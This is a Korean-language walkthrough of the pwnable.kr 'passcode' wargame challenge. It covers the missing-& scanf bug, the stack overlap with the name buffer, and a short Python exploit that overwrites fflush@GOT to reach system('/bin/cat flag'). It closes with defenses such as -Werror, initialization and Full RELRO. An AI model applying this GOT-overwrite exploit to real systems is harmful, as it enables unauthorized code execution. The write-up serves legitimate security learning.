---
title: "pwnable.kr [Toddler's Bottle] passcode 풀이 — 초기화되지 않은 포인터와 GOT 덮어쓰기"
description: "pwnable.kr passcode 문제를 REA로 분석해 scanf(\"%d\", passcode1)의 포인터 버그와 name 버퍼와의 스택 겹침을 밝히고, fflush@GOT를 덮어 임의 코드로 분기시킨 과정을 기록한다."
date: 2026-10-16
category: Security
tags: [pwnable.kr, pwn, wargame, got-overwrite, scanf, reverse-engineering]
---

> pwnable.kr은 합법적인 시스템 해킹 학습용 워게임이다. 이 글은 교육 목적의 풀이 기록이며, 마지막에 같은 결함을 실제 코드·빌드에서 어떻게 막는지도 정리했다.

[pwnable.kr](https://pwnable.kr) Toddler's Bottle의 `passcode`를 풀었다. "컴파일 경고는 떴지만 누가 신경 써?"라는 설명 그대로, 컴파일러 경고를 무시한 포인터 버그를 파고드는 문제다. `scanf`에 `&`를 빠뜨린 한 글자가 임의 주소 쓰기로 이어진다. [fd](/posts/2026-10-16-pwnable-kr-fd/) · [collision](/posts/2026-10-16-pwnable-kr-collision/) · [bof](/posts/2026-10-16-pwnable-kr-bof/)에 이어, REA로 주소를 확정해 풀었다.

![pwnable.kr Toddler's Bottle (passcode)](/images/passcode-challenge.jpg)

## 1. 문제 개요

| 항목 | 값 |
| --- | --- |
| 카테고리 | Toddler's Bottle |
| 접속 | `nc pwnable.kr 10004` (passcode 바이너리 직접 실행) |
| 특징 | non-PIE 32-bit ELF → 주소 고정, GOT 덮어쓰기에 유리 |

## 2. 소스 코드

```c
void login(){
	int passcode1;
	int passcode2;
	printf("enter passcode1 : ");
	scanf("%d", passcode1);          // ← & 가 없다! passcode1의 '값'을 주소로 사용
	fflush(stdin);
	printf("enter passcode2 : ");
	scanf("%d", passcode2);
	printf("checking...\n");
	if(passcode1==338150 && passcode2==13371337){
		setregid(getegid(), getegid());
		system("/bin/cat flag");     // ← 승리 지점
	}
	else{ printf("Login Failed!\n"); exit(0); }
}
void welcome(){
	char name[100];
	printf("enter you name : ");
	scanf("%100s", name);            // name[100] 채움
	printf("Welcome %s!\n", name);
}
int main(){ welcome(); login(); ... }
```

### 두 개의 버그

첫째, `scanf("%d", passcode1)`은 `&passcode1`이어야 하는데 `&`가 없다. `passcode1`의 값을 주소로 보고 거기에 입력한 정수를 쓴다(임의 주소 쓰기). 둘째, `passcode1`은 초기화되지 않았다. 그 값은 직전에 호출된 `welcome()`의 스택 잔재, 즉 `name` 버퍼의 특정 바이트다. 따라서 `name`으로 `passcode1` 값을 조종할 수 있다.

## 3. REA 정적 분석 — 스택 겹침과 주소 확정

REA(Hopper) 디스어셈블리로 두 프레임의 변수 위치를 읽었다.

```nasm
; welcome() : scanf("%100s", name)
0x8049324: lea eax, dword [ebp+var_70]   ; name = ebp-0x70

; login() : 첫 scanf("%d", passcode1)
0x804921e: push dword [ebp+var_10]       ; passcode1 = ebp-0x10  (값을 주소로 push)
0x8049228: call scanf
0x804923c: call fflush                    ; ← 직후 fflush(stdin) 호출
...
; 성공 분기 (승리 지점)
0x8049292: ... puts("Login OK!")
0x80492b2: call setregid
0x80492c4: call system                    ; system("/bin/cat flag")
```

`welcome`와 `login`은 `main`에서 같은 깊이로 호출되어 ebp가 같다. 따라서 두 변수의 위치가 겹친다.

```
name      = ebp - 0x70
passcode1 = ebp - 0x10
→ passcode1 은 name 의 (0x70 - 0x10) = 0x60 = 96 번째 바이트와 겹친다
```

즉 `name[96:100]` 4바이트가 그대로 `passcode1`의 값이 된다. fflush의 PLT 썽크도 읽어 GOT 주소를 확정했다.

```nasm
0x8049060: jmp dword [0x0804c014]   ; fflush@GOT = 0x0804c014  (raw: ff 25 14 c0 04 08)
```

## 4. 익스플로잇 설계 (GOT 덮어쓰기)

흐름을 엮으면 세 단계다.

1. `welcome()`에서 `name` = `"A"×96 + p32(0x0804c014)`를 입력한다. 그러면 `passcode1`의 값이 fflush@GOT 주소(0x0804c014)가 된다.
2. `login()`의 첫 `scanf("%d", passcode1)`에서 `0x08049292`의 10진수(134517394)를 입력한다. `scanf`가 그 값을 `*0x0804c014`(= fflush@GOT)에 쓴다.
3. 바로 다음 `fflush(stdin)` 호출이 `jmp [fflush@GOT]`로 0x08049292에 점프하고, `setregid` → `system("/bin/cat flag")`로 이어져 플래그가 출력된다.

passcode2는 입력할 필요도 없이, `fflush` 한 번으로 승리한다.

```python
name      = b"A"*96 + struct.pack("<I", 0x0804c014)   # fflush@GOT
passcode1 = str(0x08049292).encode()                  # = 134517394  (win addr)
sock.sendall(name + b"\n")
sock.sendall(passcode1 + b"\n")   # fflush@GOT 덮임 -> system("/bin/cat flag")
```

실행 결과(요약):

```console
enter you name : Welcome AAded...AA<\x14\xc0\x04\x08>!
enter passcode1 : Login OK!
<플래그 출력 — 공개 글에서는 가림>
```

원격 `nc pwnable.kr 10004`에서 셸 권한(passcode_pwn)으로 플래그를 읽어 해결했다. 값은 가린다. pwnable.kr의 Submit flag에 직접 입력하면 점수가 올라간다.

## 5. 왜 취약한가 — 그리고 올바른 방어

이 문제는 작은 실수 하나가 임의 주소 쓰기(arbitrary write)로 번지는 전형이다. 세 겹으로 막을 수 있었다.

첫째, 컴파일러 경고를 무시하지 않는다. `scanf("%d", passcode1)`은 `int*`가 와야 할 자리에 `int` 값을 넘기므로, 컴파일 시 `format '%d' expects argument of type 'int *'` 경고가 반드시 뜬다. 문제 설명의 "경고는 떴지만 누가 신경 써?"가 곧 취약점의 뿌리다. 경고를 에러로 승격하면 애초에 빌드가 막힌다.

```bash
# 나쁨: 경고를 흘려보냄 → 버그가 그대로 배포
gcc passcode.c -o passcode

# 좋음: 경고를 켜고 에러로 승격 → '& 누락'이 빌드 단계에서 차단
gcc -Wall -Wextra -Werror passcode.c -o passcode
```

둘째, 초기화되지 않은 변수를 쓰지 않는다. `passcode1`은 선언만 되고 초기화되지 않아, 직전 함수(`welcome`) 스택에 남은 `name` 버퍼 값을 그대로 물려받는다. 이 "스택 잔재 재사용"이 공격자가 쓰기 주소를 조종하는 통로가 됐다. 선언과 동시에 초기화하고, `-Wuninitialized`/정적 분석으로 걸러야 한다.

```c
// 나쁨: 초기화 안 됨 → 직전 프레임의 입력값을 상속
int passcode1;
scanf("%d", passcode1);     // & 도 없음

// 좋음: 초기화 + 올바른 포인터 전달 + 반환값 검증
int passcode1 = 0;
if (scanf("%d", &passcode1) != 1) { /* 입력 오류 처리 */ }
```

셋째, 설령 버그가 남아도 완화 기법으로 악용을 끊는다. 이 익스플로잇은 GOT를 덮어 `fflush` 호출을 가로채는데, **Full RELRO**로 빌드하면 GOT가 읽기 전용이 되어 덮어쓰기 자체가 불가능하다. 여기에 PIE/ASLR까지 더하면 `0x0804c014` 같은 고정 주소 가정도 깨진다.

```bash
# GOT를 읽기 전용으로: GOT overwrite 차단
gcc -Wl,-z,relro,-z,now -fPIE -pie passcode.c -o passcode
```

정리하면 1차 방어는 임의 주소 쓰기를 만드는 입력·포인터 오류를 없애는 것이고, RELRO·ASLR은 그래도 남은 결함의 악용을 막는 2차 방어다. 완화 기법은 코드 수정을 대신하지 못하며, 서로 다른 층으로 겹쳐 쌓아야 한다.

## 6. 정리

- `scanf`의 `&` 누락은 임의 주소 쓰기가 된다. 컴파일러 경고(`format '%d' expects int *`)를 무시한 대가다.
- 초기화 안 된 `passcode1`이 직전 함수 `name` 버퍼와 스택을 공유(오프셋 96)하는 점을 REA로 확정했다.
- non-PIE라 `fflush@GOT(0x0804c014)`와 승리 주소(`0x08049292`)가 고정이라, GOT를 덮어 분기를 탈취했다.
- 핵심 기법은 GOT overwrite, 즉 라이브러리 함수 호출을 원하는 코드로 가로채는 것이다.

바이너리가 무엇을 호출하는지(PLT/GOT)를 읽으면, 그 호출을 어디로 돌릴 수 있는지가 보인다.
